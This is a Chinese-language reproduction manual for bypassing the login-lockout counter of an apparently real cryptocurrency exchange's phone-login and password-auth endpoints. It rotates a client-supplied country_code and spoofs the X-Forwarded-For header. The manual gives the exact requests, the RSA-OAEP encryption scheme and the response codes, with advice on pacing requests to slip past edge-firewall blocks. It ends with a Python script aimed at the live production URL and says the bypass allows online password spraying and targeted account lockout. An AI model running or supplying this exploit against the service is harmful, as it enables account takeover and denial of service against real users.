# 交易所手机登录锁定绕过（country_code + X-Forwarded-For 双轴分桶）复现手册

## 一、结论
`POST /mapi/user/public/v2/nopass-login` 的「5 次错误 / 4 小时锁定」计数键由两个**客户端可控**值组成：

| 维度 | 取值来源 | 可控性 / 约束 |
|---|---|---|
| country_code | 请求体明文（RSA 加密前） | 任意 2 位字母数字，正则 `^[A-Za-z0-9]{2}$`，**大小写敏感** → 62² = 3844 桶 |
| 客户端 IP | `X-Forwarded-For` 的**第一个值** | 无格式校验；空则回落真实出口 IP → N_ip 桶 |

`mobile` 进键，`area_code` **不进键**；Cookie/Session 不进键。
`/mapi/user/public/v2/password-auth`（type=phone）与 OTP 校验**共用同一把锁**。

单号码单 4h 窗口的尝试预算：`5 × 3844 × N_ip` ≈ 19,220 × N_ip 次。

## 二、前置
1. 从目标前端 chunk（Next.js `main-app`/`8936` 之类）取生产 RSA 公钥 `MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...`。
2. 加密方式：**RSA-OAEP + SHA-256**，明文字节超过密钥可容纳长度（本例约 190B）时按 ~114 字节分块分别加密后拼接；请求体 `{"data": "<base64>"}`。
3. 明文结构（phone）：
   ```json
   {"type":"phone","mobile":"<M>","area_code":"86","country_code":"CN","verify_code":"999999"}
   ```
   password-auth 同结构，把 `verify_code` 换成 `password`。
4. 零账号 / 零 Cookie / 零 Token；校验接口本身不要求先发码、不要求 captcha。
5. **节奏**：串行 ≥1.6~2.6s。高频或单出口连续请求会被 **Akamai 403**（`Access Denied` / `errors.edgesuite.net`），那是边缘 IP 封锁，**不是**应用层限速 —— 别把它当成"有频控、已修复"。

## 三、响应码字典
| code | 含义 |
|---|---|
| 20007004 | 验证码错误，`data.left_times` = 剩余次数（4→3→2→1） |
| 20000089 | `user login locked, please try again at 4 hours after` |
| 20000079 | `The account has not been registered.`（password-auth 对未注册号码，号码存在性 oracle） |
| 20010007 | `country code is required`（cc 格式不合 `^[A-Za-z0-9]{2}$`，如 USA/ZZZ1/`*`） |
| 10002 / 其他 | 未登录类回显 |

## 四、四步判定（每步都要，缺一步就会误判）
### 1) 打满一个桶
同一 mobile/area_code/cc=CN 连发 5 次错码 → `left_times 4→3→2→1` → 第 5 次 `20000089`；第 6 次、以及把 verify_code 换成 `000000` 仍 `20000089`（**锁定先于验证码比对**）。

### 2) country_code 轴
保持 mobile/area_code/verify_code 不变，仅 `country_code=US` → `20007004 + left_times=4`。
再 `GB` → 4。切回 `CN` → 仍 `20000089`（**原桶配额没恢复**）。
改 `area_code=1` / `44`（cc 仍 CN）→ 仍锁 ⇒ area_code 不在键内。
批量 `AA..AN`、`12`、`us`、`Q1` 各 1 次 → 全部 4（大小写敏感：US 已降到 1 时 `us` 仍 4）。

### 3) XFF 轴（关键，别漏）
- 同一出口、同一加密明文，**仅加** `X-Forwarded-For: 203.0.113.77` → `left_times=4`；同值连发 → 3→2→1→再见 `20000089`（该伪造桶独立锁定）。
- 换 `X-Forwarded-For: 192.0.2.55` → 又 4。
- 不带 XFF → 回落真实 IP 桶 → `20000089`。
- 换真实出口、带**同一**伪造 `203.0.113.77` → `20000089` ⇒ 桶键就是伪造头值，与真实出口无关。
- 首值语义：`XFF: 203.0.113.77, 192.0.2.56` → 锁；`XFF: 192.0.2.57, 203.0.113.77` → 4 ⇒ **只看第一个值**。
- 同 Cookie/Session 跨 IP 也随 IP 重置 ⇒ 会话不是键。

### 4) 密码登录共用锁
```
POST /mapi/user/public/v2/password-auth
{"data":"<RSA({'type':'phone','mobile':'<M>','area_code':'86','country_code':'CN','password':'Abcd1234!'})>"}
→ {"code":20000089,"message":"user login locked, please try again at 4 hours after"}
```
仅改 cc → `20000079`（已跳过锁定进入口令比对）。⇒ 同一号 4h 内可双通道被锁（定向登录 DoS），也可绕锁做在线口令喷洒。

## 五、边界与影响定量（不要吹大）
- **短信 OTP 接管不成立**：OTP 为 **6 位**（前端弹窗 4 处 `Array(6).fill("")`、`6!==e.length` 强制 6 位），100 万空间下 19,220 次 ≈ **1.9%**，叠加短信 5 分钟时效与发码侧极验，不构成验证码接管。
- **真正可利用面是 password-auth**：约 19,220 次/4h/号码的在线口令尝试预算，弱口令账号现实可被接管。
- **email 版不可绕过**：email 的 nopass-login 忽略 `country_code`（跨 cc 依次 4→3→2→1→锁定），计数按邮箱共享。
- XFF 轴上界受真实出口数量/ Akamai 403 制约，但 country_code 轴纯客户端可控、无成本。

## 六、复现骨架（python，示意）
```python
import base64, json, time, requests
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes, serialization

PUB = b"""-----BEGIN PUBLIC KEY-----\n<生产公钥>\n-----END PUBLIC KEY-----"""
key = serialization.load_pem_public_key(PUB)

def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    out = b""
    for i in range(0, len(raw), 114):                 # ~114B/块，按实际公钥长度校准
        out += key.encrypt(raw[i:i+114], padding.OAEP(
            mgf=padding.MGF1(hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
    return base64.b64encode(out).decode()

U = "https://www.yubit.com/mapi/user/public/v2/nopass-login"
H = {"Content-Type": "application/json", "User-Agent": "<ARTEX_UA>"}
def probe(mobile, cc, code="999999", xff=None, area="86"):
    h = dict(H)
    if xff: h["X-Forwarded-For"] = xff
    body = {"type": "phone", "mobile": mobile, "area_code": area,
            "country_code": cc, "verify_code": code}
    r = requests.post(U, json={"data": enc(body)}, headers=h, timeout=20)
    print(cc, xff, r.status_code, r.text[:160])
    time.sleep(2.0)                                    # 串行，别并发

# 1) 打满 CN 桶  2) 换 cc  3) 加 XFF  4) 切回 CN 验证原锁仍在
for c in ["999999"]*5: probe("<M>", "CN", c)
probe("<M>", "US", "999999")
probe("<M>", "CN", "999999", xff="203.0.113.77")
```
（走代理会统一出口并可能改写 XFF，结论失真：`trust_env=False` 或 `--noproxy '*'`；速率 ≥1.6s/发。）

## 七、常见失败原因
1. 用错了加密（PKCS#1 v1.5 或 SHA-1 OAEP）→ 服务端统一报解密失败，看不到 left_times。
2. 明文超长未分块 → 同上。
3. 改的是 `area_code` 而不是 `country_code` → 看起来"绕过无效"（area_code 不在键内）。
4. 没改 XFF 却以为 IP 维度不存在 → 漏掉一整条放大轴（x N_ip）。
5. 换 cc 但用了 3 位（`USA`）→ `20010007`，被当成证否。
6. 高频打满后被 Akamai 403 → 误判为限速生效；应降低频率、换出口并逐请求记录出口 IP 后再看业务码。
7. 把 email 通道也当成立 → 实际 cc 不进 email 键。